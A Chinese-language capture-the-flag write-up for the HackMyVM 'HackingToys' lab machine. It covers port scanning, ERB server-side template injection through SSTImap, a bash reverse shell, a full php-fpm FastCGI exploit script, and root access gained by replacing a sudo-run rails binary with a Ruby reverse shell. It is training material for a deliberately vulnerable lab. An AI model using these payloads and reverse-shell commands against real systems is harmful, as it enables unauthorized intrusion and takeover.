---
date: 2024-12-10T17:25:44+08:00
title : 'HackMyVM-HackingToys'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.31.32 -p 22,3000 -o nmap_tcp
22/tcp   open  ssh      OpenSSH 9.2p1 Debian 2+deb12u2 (protocol 2.0)
| ssh-hostkey:
|   256 e7:ce:f2:f6:5d:a7:47:5a:16:2f:90:07:07:33:4e:a9 (ECDSA)
|_  256 09:db:b7:e8:ee:d4:52:b8:49:c3:cc:29:a5:6e:07:35 (ED25519)
3000/tcp open  ssl/ppp?
|_ssl-date: TLS randomness does not represent time
| fingerprint-strings:
|   GenericLines:
|     HTTP/1.0 400 Bad Request
|     Content-Length: 930
|     Puma caught this error: Invalid HTTP format, parsing fails. Are you trying to open an SSL connection to a non-SSL Puma? (Puma::HttpParserError)
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/client.rb:268:in `execute'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/client.rb:268:in `try_to_finish'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/server.rb:298:in `reactor_wakeup'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/server.rb:248:in `block in run'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/reactor.rb:119:in `wakeup!'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/reactor.rb:76:in `block in select_loop'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/reactor.rb:76:in `select'
|     /usr/local/rvm/gems/ruby-3.1.0/gems/puma-6.4.2/lib/puma/reactor.rb:76:in `select_loop'
|     /usr/loc
|   GetRequest:
|     HTTP/1.0 403 Forbidden
|     content-type: text/html; charset=UTF-8
|     Content-Length: 5702
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <meta charset="utf-8" />
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <meta name="turbo-visit-control" content="reload">
|     <title>Action Controller: Exception caught</title>
|     <style>
|     body {
|     background-color: #FAFAFA;
|     color: #333;
|     color-scheme: light dark;
|     supported-color-schemes: light dark;
|     margin: 0px;
|     body, p, ol, ul, td {
|     font-family: helvetica, verdana, arial, sans-serif;
|     font-size: 13px;
|     line-height: 18px;
|     font-size: 11px;
|     white-space: pre-wrap;
|     pre.box {
|     border: 1px solid #EEE;
|     padding: 10px;
|     margin: 0px;
|     width: 958px;
|     header {
|     color: #F0F0F0;
|     background: #C00;
|_    padding:
| ssl-cert: Subject: organizationName=Internet Widgits Pty Ltd/stateOrProvinceName=Some-State/countryName=FR
| Not valid before: 2024-05-20T15:36:20
|_Not valid after:  2038-01-27T15:36:20
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3000-TCP:V=7.94SVN%T=SSL%I=7%D=12/10%Time=675808B6%P=x86_64-pc-linu
SF:x-gnu%r(GenericLines,3EF,"HTTP/1\.0\x20400\x20Bad\x20Request\r\nContent
SF:-Length:\x20930\r\n\r\nPuma\x20caught\x20this\x20error:\x20Invalid\x20H
SF:TTP\x20format,\x20parsing\x20fails\.\x20Are\x20you\x20trying\x20to\x20o
SF:pen\x20an\x20SSL\x20connection\x20to\x20a\x20non-SSL\x20Puma\?\x20\(Pum
SF:a::HttpParserError\)\n/usr/local/rvm/gems/ruby-3\.1\.0/gems/puma-6\.4\.
SF:2/lib/puma/client\.rb:268:in\x20`execute'\n/usr/local/rvm/gems/ruby-3\.
SF:1\.0/gems/puma-6\.4\.2/lib/puma/client\.rb:268:in\x20`try_to_finish'\n/
SF:usr/local/rvm/gems/ruby-3\.1\.0/gems/puma-6\.4\.2/lib/puma/server\.rb:2
SF:98:in\x20`reactor_wakeup'\n/usr/local/rvm/gems/ruby-3\.1\.0/gems/puma-6
SF:\.4\.2/lib/puma/server\.rb:248:in\x20`block\x20in\x20run'\n/usr/local/r
SF:vm/gems/ruby-3\.1\.0/gems/puma-6\.4\.2/lib/puma/reactor\.rb:119:in\x20`
SF:wakeup!'\n/usr/local/rvm/gems/ruby-3\.1\.0/gems/puma-6\.4\.2/lib/puma/r
SF:eactor\.rb:76:in\x20`block\x20in\x20select_loop'\n/usr/local/rvm/gems/r
SF:uby-3\.1\.0/gems/puma-6\.4\.2/lib/puma/reactor\.rb:76:in\x20`select'\n/
SF:usr/local/rvm/gems/ruby-3\.1\.0/gems/puma-6\.4\.2/lib/puma/reactor\.rb:
SF:76:in\x20`select_loop'\n/usr/loc")%r(GetRequest,169E,"HTTP/1\.0\x20403\
SF:x20Forbidden\r\ncontent-type:\x20text/html;\x20charset=UTF-8\r\nContent
SF:-Length:\x205702\r\n\r\n<!DOCTYPE\x20html>\n<html\x20lang=\"en\">\n<hea
SF:d>\n\x20\x20<meta\x20charset=\"utf-8\"\x20/>\n\x20\x20<meta\x20name=\"v
SF:iewport\"\x20content=\"width=device-width,\x20initial-scale=1\">\n\x20\
SF:x20<meta\x20name=\"turbo-visit-control\"\x20content=\"reload\">\n\x20\x
SF:20<title>Action\x20Controller:\x20Exception\x20caught</title>\n\x20\x20
SF:<style>\n\x20\x20\x20\x20body\x20{\n\x20\x20\x20\x20\x20\x20background-
SF:color:\x20#FAFAFA;\n\x20\x20\x20\x20\x20\x20color:\x20#333;\n\x20\x20\x
SF:20\x20\x20\x20color-scheme:\x20light\x20dark;\n\x20\x20\x20\x20\x20\x20
SF:supported-color-schemes:\x20light\x20dark;\n\x20\x20\x20\x20\x20\x20mar
SF:gin:\x200px;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20body,\x20p,\x20ol,\x
SF:20ul,\x20td\x20{\n\x20\x20\x20\x20\x20\x20font-family:\x20helvetica,\x2
SF:0verdana,\x20arial,\x20sans-serif;\n\x20\x20\x20\x20\x20\x20font-size:\
SF:x20\x20\x2013px;\n\x20\x20\x20\x20\x20\x20line-height:\x2018px;\n\x20\x
SF:20\x20\x20}\n\n\x20\x20\x20\x20pre\x20{\n\x20\x20\x20\x20\x20\x20font-s
SF:ize:\x2011px;\n\x20\x20\x20\x20\x20\x20white-space:\x20pre-wrap;\n\x20\
SF:x20\x20\x20}\n\n\x20\x20\x20\x20pre\.box\x20{\n\x20\x20\x20\x20\x20\x20
SF:border:\x201px\x20solid\x20#EEE;\n\x20\x20\x20\x20\x20\x20padding:\x201
SF:0px;\n\x20\x20\x20\x20\x20\x20margin:\x200px;\n\x20\x20\x20\x20\x20\x20
SF:width:\x20958px;\n\x20\x20\x20\x20}\n\n\x20\x20\x20\x20header\x20{\n\x2
SF:0\x20\x20\x20\x20\x20color:\x20#F0F0F0;\n\x20\x20\x20\x20\x20\x20backgr
SF:ound:\x20#C00;\n\x20\x20\x20\x20\x20\x20padding:");
MAC Address: 08:00:27:AA:5A:1A (Oracle VirtualBox virtual NIC)

$ sudo nmap -sU --top-ports 25 192.168.31.32 -o nmap_udp
PORT      STATE         SERVICE
53/udp    open|filtered domain
67/udp    closed        dhcps
68/udp    open|filtered dhcpc
69/udp    open|filtered tftp
111/udp   open|filtered rpcbind
123/udp   open|filtered ntp
135/udp   open|filtered msrpc
137/udp   closed        netbios-ns
138/udp   open|filtered netbios-dgm
139/udp   open|filtered netbios-ssn
161/udp   closed        snmp
162/udp   closed        snmptrap
445/udp   closed        microsoft-ds
500/udp   open|filtered isakmp
514/udp   closed        syslog
520/udp   closed        route
631/udp   open|filtered ipp
998/udp   closed        puparp
1434/udp  closed        ms-sql-m
1701/udp  closed        L2TP
1900/udp  open|filtered upnp
4500/udp  open|filtered nat-t-ike
5353/udp  closed        zeroconf
49152/udp open|filtered unknown
49154/udp closed        unknown
MAC Address: 08:00:27:AA:5A:1A (Oracle VirtualBox virtual NIC)
```

下面是访问https://192.168.33.218:3000/的结果，注意，这里我们通过指纹探测可以知道开启了ssl服务，所以我们必须以https的方式进行访问

或者使用

```text
$ curl -k https://192.168.33.218:3000/

$ gobuster dir -u https://192.168.33.218:3000 -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt -b 400,401,404,500 -x html,php,bak,tmp,old,jpg,txt,zip -k
/search               (Status: 200) [Size: 4112]
/search.html          (Status: 200) [Size: 4112]
/search.php           (Status: 200) [Size: 4112]
/search.tmp           (Status: 200) [Size: 4112]
/search.bak           (Status: 200) [Size: 4112]
/search.old           (Status: 200) [Size: 4112]
```

我们尝试访问页面没有变化并且并没有下载之类的反应。

```text
$ python3 -c "import urllib.parse; print(urllib.parse.quote('<%= 7*7 %>'))"
%3C%25%3D%207%2A7%20%25%3E
$ curl -k "https://192.168.33.218:3000/search?query=TEST&message=%3C%25%3D%207%2A7%20%25%3E" 2>/dev/null | grep "49"
...
    <div class="message">49</div>


$ python sstimap.py -u "https://192.168.33.218:3000/search?query=TEST&message=query=TEST&message=*" --random-user-agent
[*] Scanning url: https://192.168.33.218:3000/search?query=TEST&message=query=TEST&message=*
[*] Testing if Query parameter 'message' is injectable
[*] Erb plugin is testing rendering with tag '*'
[+] Erb plugin has confirmed injection with tag '*'
[+] SSTImap identified the following injection point:

  Query parameter: message
  Engine: Erb
  Injection: *
  Context: text
  OS: x86_64-linux
  Technique: render
  Capabilities:

    Shell command execution: ok
    Bind and reverse shell: ok
    File write: ok
    File read: ok
    Code evaluation: ok, ruby code

[+] Rerun SSTImap providing one of the following options:
    --interactive                Run SSTImap in interactive mode to switch between exploitation modes without losing progress.
    --os-shell                   Prompt for an interactive operating system shell.
    --os-cmd                     Execute an operating system command.
    --eval-shell                 Prompt for an interactive shell on the template engine base language.
    --eval-cmd                   Evaluate code in the template engine base language.
    --tpl-shell                  Prompt for an interactive shell on the template engine.
    --tpl-cmd                    Inject code in the template engine.
    --bind-shell PORT            Connect to a shell bind to a target port.
    --reverse-shell HOST PORT    Send a shell back to the attacker's port.
    --upload LOCAL REMOTE        Upload files to the server.
    --download REMOTE LOCAL      Download remote files.

$ python sstimap.py -u "https://192.168.33.218:3000/search?query=TEST&message=query=TEST&message=*" --random-user-agent --os-shell
[+] Run commands on the operating system.
x86_64-linux $ id
uid=1000(lidia) gid=1000(lidia) groups=1000(lidia),100(users),1002(rvm)

x86_64-linux $ bash -c "bash -i >& /dev/tcp/192.168.33.55/1234 0>&1"
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.33.55] from (UNKNOWN) [192.168.33.218] 49660
lidia@hacktoys:/opt/app/gadgets$

lidia@hacktoys:~$ ss -tunlp
Netid      State       Recv-Q      Send-Q            Local Address:Port             Peer Address:Port      Process
udp        UNCONN      0           0                       0.0.0.0:68                    0.0.0.0:*
tcp        LISTEN      0           511                   127.0.0.1:80                    0.0.0.0:*
tcp        LISTEN      0           4096                  127.0.0.1:9000                  0.0.0.0:*
tcp        LISTEN      0           1024                    0.0.0.0:3000                  0.0.0.0:*          users:(("ruby",pid=486,fd=7))
tcp        LISTEN      0           128                     0.0.0.0:22                    0.0.0.0:*
tcp        LISTEN      0           128                        [::]:22                       [::]:*

lidia@hacktoys:~$ ./socatx64 TCP-LISTEN:8888,reuseaddr,fork TCP:127.0.0.1:9000
$ nmap 192.168.33.218 -p 8888 -sVC
PORT     STATE SERVICE         VERSION
8888/tcp open  sun-answerbook?
MAC Address: 08:00:27:07:C2:E2 (Oracle VirtualBox virtual NIC)

lidia@hacktoys:~$ ps -faux
root         511  0.0  0.7 204508 22336 ?        Ss   13:38   0:00 php-fpm: master process (/etc/php/8.2/fpm/php-fpm.conf)
dodi         553  0.0  0.3 204996  9448 ?        S    13:38   0:00  \_ php-fpm: pool www
dodi         554  0.0  0.3 204996  9448 ?        S    13:38   0:00  \_ php-fpm: pool www
```

你可以去网上查一下php-fpm这个服务，它就是默认9000的

你也可以去查找本地的配置文件

```text
lidia@hacktoys:~$ cat /etc/php/8.2/fpm/php-fpm.conf
...
include=/etc/php/8.2/fpm/pool.d/*.conf

idia@hacktoys:~$ cat  /etc/php/8.2/fpm/pool.d/www.conf | grep 9000
...
listen = 127.0.0.1:9000
...


lidia@hacktoys:~$ vi exp.sh
lidia@hacktoys:~$ cat exp.sh
#!/bin/bash

HOST=$1
PORT=$2
COMMAND=$3

# Creating the payload with the specified command
PAYLOAD="<?php echo '<!--'; system('$COMMAND'); echo '-->';"

# Path to the existing file
FILENAMES="/var/www/html/index.php"

# Encode the payload in base64
B64=$(echo "$PAYLOAD" | base64)

# Loop for each specified file
for FN in $FILENAMES; do
    OUTPUT=$(mktemp)  # Create a temporary file for the output

    # Execute the CGI command with modified environment variables
    env -i \
      PHP_VALUE="allow_url_include=1"$'\n'"allow_url_fopen=1"$'\n'"auto_prepend_file='data://text/plain;base64,$B64'" \
      SCRIPT_FILENAME=$FN \
      SCRIPT_NAME=$FN \
      REQUEST_METHOD=POST \
      cgi-fcgi -bind -connect $HOST:$PORT &> $OUTPUT

    # Print the output
    cat $OUTPUT
done

lidia@hacktoys:~$ bash exp.sh 127.0.0.1 9000 "whoami" |grep '<!--'
<!--dodi
    <!-- Font Awesome CDN link-->
    <!-- Latest compiled and minified CSS -->
    <!-- JS link-->

lidia@hacktoys:~$ bash exp.sh 127.0.0.1 9000 'bash -c "bash -i >& /dev/tcp/192.168.31.240/1234 0>&1"'
$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.9] 48606
dodi@hacktoys:/var/www/html$ id
uid=1001(dodi) gid=1001(dodi) groups=1001(dodi),100(users)

dodi@hacktoys:~$ cat user.txt
b075b24bdb11990e185c32c43539c39f

dodi@hacktoys:~$ sudo -l
Matching Defaults entries for dodi on hacktoys:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User dodi may run the following commands on hacktoys:
    (ALL : ALL) NOPASSWD: /usr/local/bin/rvm_rails.sh

dodi@hacktoys:~$ ls -la /usr/local/bin/rvm_rails.sh
-rwxr-xr-x 1 root root 660 May 20  2024 /usr/local/bin/rvm_rails.sh

dodi@hacktoys:~$ cat /usr/local/bin/rvm_rails.sh
#!/bin/bash
...
exec /usr/local/rvm/gems/ruby-3.1.0/bin/rails "$@"

dodi@hacktoys:~$ ls -la /usr/local/rvm/gems/ruby-3.1.0/bin/rails
-rwxrwxr-x 1 root rvm 566 May 20  2024 /usr/local/rvm/gems/ruby-3.1.0/bin/rails
```

我们想到 lidia 的组

```text
lidia@hacktoys:~$ id
uid=1000(lidia) gid=1000(lidia) groups=1000(lidia),100(users),1002(rvm)

lidia@hacktoys:~$ cat /usr/local/rvm/gems/ruby-3.1.0/bin/rails
#!/usr/bin/env ruby
require 'socket'
spawn("sh",[:in,:out,:err]=>TCPSocket.new("192.168.31.240",6666))

$ nc -lvnp 6666
listening on [any] 6666 ...
connect to [192.168.31.240] from (UNKNOWN) [192.168.31.9] 52822
whoami
root

root@hacktoys:~# id
uid=0(root) gid=0(root) groups=0(root),1002(rvm)

root@hacktoys:~# cat root.txt
64aa5a7aaf42af74ee6b59d5ac5c1509
```
